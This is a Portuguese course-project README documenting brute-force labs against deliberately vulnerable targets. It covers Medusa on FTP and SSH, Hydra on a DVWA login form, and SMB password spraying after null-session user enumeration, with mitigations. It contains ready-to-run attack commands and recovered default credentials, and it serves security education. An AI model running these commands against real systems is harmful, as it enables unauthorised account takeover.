# 🔐 Ataques de Força Bruta com Medusa e Kali Linux

Projeto prático de **auditoria de senhas** em ambiente controlado e isolado,
cobrindo força bruta em **FTP**, automação em **formulário web (DVWA)** e
**password spraying em SMB** com enumeração de usuários — além dos respectivos
controles de mitigação.

> 🎓 Desafio de projeto da **DIO (Digital Innovation One)** — formação em
> fundamentos de segurança ofensiva/defensiva.

---

## ⚠️ Aviso Legal e Ético

Todo o conteúdo deste repositório destina-se **exclusivamente a fins
educacionais** e foi executado em um **laboratório isolado**, composto por
máquinas virtuais em rede *host-only* (sem acesso à internet), usando alvos
**propositalmente vulneráveis** (Metasploitable 2 / DVWA).

**Testar esses ataques contra sistemas de terceiros sem autorização por escrito
é crime** (no Brasil, Lei 12.737/2012 — "Lei Carolina Dieckmann" — e Lei Geral
de Proteção de Dados). Use este conhecimento para **defender**, nunca para atacar.

---

## 📑 Índice

1. [Objetivos de aprendizagem](#-objetivos-de-aprendizagem)
2. [Fundamentos: autenticação e força bruta](#-fundamentos-autenticação-e-força-bruta)
3. [Arquitetura do laboratório](#-arquitetura-do-laboratório)
4. [Ferramentas utilizadas](#-ferramentas-utilizadas)
5. [Estrutura do repositório](#-estrutura-do-repositório)
6. [Cenário 1 — Força bruta em FTP (Medusa)](#-cenário-1--força-bruta-em-ftp-medusa)
7. [Cenário 2 — Formulário web DVWA](#-cenário-2--formulário-web-dvwa)
8. [Cenário 3 — Password spraying em SMB](#-cenário-3--password-spraying-em-smb)
9. [Cenário extra — Força bruta em SSH (Medusa)](#-cenário-extra--força-bruta-em-ssh-medusa)
10. [Wordlists](#-wordlists)
11. [Medidas de mitigação](#-medidas-de-mitigação)
12. [Lições aprendidas](#-lições-aprendidas)
13. [Referências](#-referências)

---

## 🎯 Objetivos de aprendizagem

Ao concluir este projeto, é possível:

- Compreender ataques de força bruta em diferentes serviços (FTP, Web, SMB, SSH);
- Utilizar o **Kali Linux** e o **Medusa** para auditoria de senhas em ambiente controlado;
- Documentar processos técnicos de forma clara e reprodutível;
- Reconhecer vulnerabilidades comuns de autenticação e propor mitigações;
- Utilizar o **GitHub** como portfólio técnico.

---

## 🧠 Fundamentos: autenticação e força bruta

### Protocolos de autenticação

A maioria dos serviços de rede valida identidade por **usuário + senha**. Quando
o protocolo aceita tentativas ilimitadas, não impõe atraso entre elas e não
exige um segundo fator, ele fica exposto a ataques automatizados de adivinhação.

### Tipos de ataque de força bruta

| Tipo | Descrição |
|------|-----------|
| **Força bruta pura (permutação)** | Testa todas as combinações possíveis de um conjunto de caracteres. Garantido, porém inviável para senhas longas (explosão combinatória). |
| **Ataque de dicionário** | Testa uma lista de senhas prováveis (vazamentos, senhas comuns). Muito mais eficiente na prática. |
| **Ataque híbrido** | Combina dicionário + permutação (ex.: palavra-base + sufixo numérico). |
| **Mangling rules** | Aplica transformações a palavras-base: capitalização, *leetspeak* (`a→@`, `e→3`), sufixos (`2024`, `!`). |
| **Junção de listas** | Combina várias wordlists em uma só, removendo duplicatas. |

### Password spraying × Credential stuffing

- **Password spraying:** testa **uma** senha comum contra **muitos** usuários.
  Evita o bloqueio de conta (*lockout*), que normalmente dispara após poucas
  tentativas **no mesmo** usuário.
- **Credential stuffing:** reutiliza pares usuário/senha **já vazados** em outros
  serviços, apostando que a vítima repete credenciais.

---

## 🏗️ Arquitetura do laboratório

```
                 Rede Host-Only (vboxnet0) — 192.168.56.0/24
                 SEM acesso à internet / rede doméstica
   ┌─────────────────────────────┐        ┌─────────────────────────────┐
   │        KALI LINUX           │        │      METASPLOITABLE 2       │
   │     (máquina atacante)      │        │   (alvo vulnerável de        │
   │                             │        │        propósito)            │
   │  Medusa / Hydra / nmap      │ ─────▶ │  FTP(21) SSH(22) HTTP(80)    │
   │  192.168.56.101             │        │  Samba(139/445) + DVWA       │
   └─────────────────────────────┘        │  192.168.56.102             │
                                           └─────────────────────────────┘
```

A configuração completa da rede está em
[`configs/rede-host-only.md`](configs/rede-host-only.md).

> 💡 **Nota sobre as evidências deste repositório:** as saídas em
> [`evidencias/`](evidencias/) foram geradas em um laboratório equivalente, com
> os **mesmos serviços** subidos localmente (servidores FTP, web e Samba de teste
> com credenciais fracas idênticas aos padrões do Metasploitable 2/DVWA). Os
> scripts em [`scripts/`](scripts/) que sobem esses serviços de laboratório têm
> prefixo `_lab_`, para você reproduzir sem precisar das VMs — mas os ataques
> funcionam igualmente contra o Metasploitable 2 real, bastando apontar o IP.

---

## 🧰 Ferramentas utilizadas

| Ferramenta | Versão | Uso no projeto |
|------------|--------|----------------|
| **Medusa** | 2.2 | Força bruta em FTP, SSH e SMB |
| **Hydra** (THC) | 9.5 | Formulário web (http-post-form) — ver nota no Cenário 2 |
| **rpcclient / smbclient** (Samba) | 4.x | Enumeração de usuários e validação SMB |
| **nmap** | — | Descoberta de serviços/portas |
| **crunch** | — | Geração de wordlists por permutação |

> Todas já vêm instaladas no **Kali Linux**. Em outra distro:
> `sudo apt install medusa hydra smbclient nmap crunch`.

---

## 📂 Estrutura do repositório

```
projeto-medusa/
├── README.md
├── wordlists/
│   ├── usuarios.txt              # usuários comuns
│   ├── usuarios_smb.txt          # usuários enumerados via SMB
│   ├── senhas.txt                # dicionário de senhas fracas
│   ├── senhas_spray.txt          # senhas comuns para spraying
│   ├── senhas_combinada.txt      # junção de listas (gerada)
│   ├── mangled.txt               # mangling rules (gerada)
│   └── pin_4digitos.txt          # permutação pura 0000-9999 (gerada)
├── scripts/
│   ├── ataque_ftp.sh             # Cenário 1 (Medusa / FTP)
│   ├── ataque_dvwa.sh            # Cenário 2 (Hydra / web form)
│   ├── ataque_smb_spray.sh       # Cenário 3 (enum + Medusa spraying)
│   ├── smb_spray_verificado.sh   # validação real do spraying (smbclient)
│   ├── gerar_wordlist.sh         # gera as wordlists derivadas
│   ├── _lab_ftp_server.py        # servidor FTP de laboratório (demo local)
│   └── _lab_web_login.py         # login web estilo DVWA (demo local)
├── configs/
│   ├── rede-host-only.md         # configuração da rede isolada
│   └── smb.conf.lab              # config Samba do laboratório
├── evidencias/                   # saídas reais das execuções
└── images/                       # (opcional) capturas de tela do seu lab
```

---

## 🟠 Cenário 1 — Força bruta em FTP (Medusa)

O `vsftpd 2.3.4` do Metasploitable 2 aceita o login padrão `msfadmin:msfadmin` e
não limita tentativas — alvo ideal para demonstrar força bruta.

### Comando

```bash
medusa -h 192.168.56.102 \
       -U wordlists/usuarios.txt \
       -P wordlists/senhas.txt \
       -M ftp -t 4 -f
```

| Flag | Significado |
|------|-------------|
| `-h` | host alvo |
| `-U` / `-P` | arquivos de usuários / senhas |
| `-M ftp` | módulo FTP |
| `-t 4` | 4 threads paralelas |
| `-f` | para ao encontrar a 1ª credencial válida |

### Evidência (saída real — [`evidencias/01_ftp_medusa_output.txt`](evidencias/01_ftp_medusa_output.txt))

```
ACCOUNT CHECK: [ftp] Host: 127.0.0.1 User: msfadmin Password: msfadmin (5 of 18 complete)
ACCOUNT FOUND: [ftp] Host: 127.0.0.1 User: msfadmin Password: msfadmin [SUCCESS]
```

✅ Credencial descoberta: **`msfadmin:msfadmin`**.

---

## 🟠 Cenário 2 — Formulário web DVWA

Automação de tentativas no formulário de login web. O DVWA valida
`admin:password` por padrão.

### ⚙️ Nota técnica importante — Medusa × Hydra em formulários

O módulo **`web-form` do Medusa 2.2 é instável** e sofreu *segmentation fault*
no laboratório (evidência em
[`evidencias/02_dvwa_webform_medusa_output.txt`](evidencias/02_dvwa_webform_medusa_output.txt)):

```
Segmentation fault
Exit code do Medusa web-form: 139 (139 = Segmentation fault)
```

Por isso, para formulários web usei o **Hydra**, que é a ferramenta padrão e
mais confiável para esse cenário. O desafio permite explicitamente experimentar
outras ferramentas — e documentar **por que** trocar de ferramenta é, por si só,
um aprendizado relevante.

### Comando (Hydra)

```bash
hydra -L wordlists/usuarios.txt -P wordlists/senhas.txt \
      192.168.56.102 http-post-form \
      "/login.php:username=^USER^&password=^PASS^&Login=Login:Login failed" \
      -t 4 -f
```

A sintaxe `http-post-form` tem 3 campos separados por `:`
1. **caminho** do formulário (`/login.php`);
2. **corpo** do POST, com `^USER^` e `^PASS^` como marcadores;
3. **condição de falha** (`Login failed`) — se o texto **não** aparecer, o login
   deu certo.

> 🔑 No DVWA real é preciso enviar o cookie de sessão (`PHPSESSID`) e, em versões
> mais novas, o token anti-CSRF (`user_token`). Faça login manual uma vez, copie o
> `PHPSESSID` do navegador, ajuste a segurança para *low* e passe-o ao script
> [`scripts/ataque_dvwa.sh`](scripts/ataque_dvwa.sh).

### Evidência (saída real — [`evidencias/02_dvwa_webform_hydra_output.txt`](evidencias/02_dvwa_webform_hydra_output.txt))

```
[8080][http-post-form] host: 127.0.0.1   login: admin   password: password
[STATUS] attack finished for 127.0.0.1 (valid pair found)
1 of 1 target successfully completed, 1 valid password found
```

✅ Credencial descoberta: **`admin:password`**.

---

## 🟠 Cenário 3 — Password spraying em SMB

Em vez de muitas senhas contra um usuário (que dispara bloqueio), testamos
**uma senha comum contra vários usuários** — mas antes é preciso **enumerar**
quem existe.

### Passo 1 — Enumeração de usuários

```bash
rpcclient -U "" -N 192.168.56.102 -c "enumdomusers"
```

Evidência ([`evidencias/03_smb_enum_output.txt`](evidencias/03_smb_enum_output.txt)):

```
user:[bob] rid:[0x3e8]
user:[alice] rid:[0x3e9]
user:[carlos] rid:[0x3ea]
user:[suporte] rid:[0x3eb]
user:[admin] rid:[0x3ec]
```

### Passo 2 — Spraying com Medusa

```bash
medusa -h 192.168.56.102 -U wordlists/usuarios_smb.txt -p 'Verao@2024' -M smbnt
```

Repare que usamos `-p` (minúsculo = **uma** senha), não `-P`.

### ⚠️ Limitação real descoberta: `smbnt` × Samba moderno

O módulo **`smbnt` do Medusa 2.2 é legado (SMBv1)**. Contra o Samba 3.0.20 do
**Metasploitable 2 ele funciona normalmente**, mas contra um **Samba 4.x moderno**
ele negocia mal o modo de segurança e gera **falsos positivos** — marca *todos*
os usuários como "FOUND" com um erro
([`evidencias/04_smb_spray_medusa_output.txt`](evidencias/04_smb_spray_medusa_output.txt)):

```
ERROR: smbnt.mod: Unknown security mode request: 00. Proceeding using ENCRYPTED password mode.
ACCOUNT FOUND: [smbnt] User: bob Password: Verao@2024 [ERROR (0xFFFFFF:UNKNOWN_ERROR_CODE)]
```

Note o `[ERROR ...]` em vez de `[SUCCESS]` — não é uma credencial confiável.

### Passo 3 — Validação real (ground truth)

Para confirmar, usei um script com `smbclient`, que autentica de verdade
([`scripts/smb_spray_verificado.sh`](scripts/smb_spray_verificado.sh)):

```bash
./scripts/smb_spray_verificado.sh 192.168.56.102 445 wordlists/usuarios_smb.txt 'Verao@2024'
```

Evidência ([`evidencias/05_smb_spray_verificado_output.txt`](evidencias/05_smb_spray_verificado_output.txt)):

```
[-] invalido: bob
[-] invalido: alice
[+] VALIDO:   carlos : Verao@2024
[+] VALIDO:   suporte : Verao@2024
[-] invalido: admin
```

✅ Senha reutilizada por **`carlos`** e **`suporte`** — exatamente o que o
*spraying* procura: uma senha fraca compartilhada entre contas.

> 🧩 **Lição:** sempre valide o resultado de uma ferramenta de força bruta.
> Um "FOUND" não é prova — confirme o acesso manualmente.

---

## 🟢 Cenário extra — Força bruta em SSH (Medusa)

Para mostrar o Medusa funcionando de forma limpa em um segundo serviço:

```bash
medusa -h 192.168.56.102 -U usuario.txt -P wordlists/senhas.txt -M ssh -t 1 -f
```

Evidência ([`evidencias/06_ssh_medusa_output.txt`](evidencias/06_ssh_medusa_output.txt)):

```
ACCOUNT FOUND: [ssh] Host: 127.0.0.1 User: labuser Password: service123 [SUCCESS]
```

✅ Credencial descoberta: **`labuser:service123`**.

> ⚠️ Em SSH, use poucas threads (`-t 1` ou `-t 2`): muitas conexões simultâneas
> acionam `MaxStartups` do servidor e geram erros/ruído.

---

## 📝 Wordlists

| Arquivo | Como foi feito |
|---------|----------------|
| `usuarios.txt`, `senhas.txt` | Escritos à mão com usuários/senhas clássicos |
| `senhas_spray.txt` | Senhas "sazonais" comuns em empresas |
| `pin_4digitos.txt` | **Permutação pura** (`crunch 4 4 0123456789`) → 10.000 combinações |
| `mangled.txt` | **Mangling rules**: capitalização, sufixos e *leetspeak* |
| `senhas_combinada.txt` | **Junção** de `senhas.txt` + `mangled.txt` |

Gere as derivadas com:

```bash
./scripts/gerar_wordlist.sh
```

> Exemplo de *leetspeak* gerado: `empresa → 3mpr3s@`, `suporte → sup0rt3`.

---

## 🛡️ Medidas de mitigação

### Por serviço

| Serviço | Mitigações |
|---------|------------|
| **FTP** | Abandonar FTP puro → usar **SFTP/FTPS**; desativar login anônimo; credenciais fortes; restringir por IP/firewall. |
| **Web (login)** | **CAPTCHA** após X falhas; *rate limiting*; bloqueio temporal progressivo; **MFA**; token anti-CSRF; não revelar se o erro foi no usuário ou na senha. |
| **SMB** | Desabilitar **SMBv1**; bloquear sessão nula (`restrict anonymous`); política de **lockout**; segmentação de rede; monitorar eventos 4625 (falha de logon). |
| **SSH** | Autenticação por **chave** (desativar senha); **fail2ban**; `PermitRootLogin no`; porta não-padrão; `AllowUsers`; MFA. |

### Controles gerais (valem para todos)

1. **Políticas de senha forte** — comprimento mínimo, complexidade e verificação
   contra listas de senhas vazadas.
2. **MFA / 2FA** — anula a maior parte dos ataques de senha, inclusive *stuffing*.
3. **Bloqueio de conta (lockout)** e **rate limiting** — tornam a força bruta inviável.
4. **Monitoramento e alertas** — detectar picos de falhas de login (SIEM/SOC).
5. **Bloqueio de credenciais padrão** — trocar `admin/admin`, `msfadmin/msfadmin` etc.
6. **Princípio do menor privilégio** — limitar o dano de uma conta comprometida.

> 🧪 Teste as mitigações: habilite `fail2ban` no alvo e repita o cenário de SSH
> para ver o IP do Kali ser bloqueado no meio do ataque.

---

## 💡 Lições aprendidas

- **Força bruta vive de senhas fracas e previsíveis.** Senhas padrão e
  reutilizadas foram o elo mais fraco em todos os cenários.
- **Ferramenta não é dogma.** O Medusa é excelente para FTP/SSH, mas o módulo
  `web-form` travou e o `smbnt` (legado) deu falso positivo em Samba moderno —
  conhecer as alternativas (Hydra, validação com `smbclient`) faz parte do ofício.
- **Sempre valide o resultado.** Um "ACCOUNT FOUND" com erro não é acesso. Na
  dúvida, confirme o login manualmente.
- **Enumeração vem antes do spraying.** Sem saber quais usuários existem, o
  *spraying* é cego.
- **Defesa > ataque.** O valor do exercício está em entender o ataque para
  implementar as mitigações certas.

---

## 📚 Referências

- [Medusa — Foofus / repositório oficial](https://github.com/jmk-foofus/medusa)
- [THC-Hydra](https://github.com/vanhauser-thc/thc-hydra)
- [Kali Linux — Documentação](https://www.kali.org/docs/)
- [Metasploitable 2 — Rapid7](https://docs.rapid7.com/metasploit/metasploitable-2/)
- [DVWA — Damn Vulnerable Web Application](https://github.com/digininja/DVWA)
- [OWASP — Brute Force Attack](https://owasp.org/www-community/attacks/Brute_force_attack)
- [OWASP — Credential Stuffing](https://owasp.org/www-community/attacks/Credential_stuffing)
- [DIO — GitHub Quickstart](https://github.com/digitalinnovationone/github-quickstart)

---

<div align="center">

**Projeto desenvolvido como parte da formação em Segurança da DIO.**
Feito para aprender a **defender** — use com responsabilidade. 🛡️

</div>
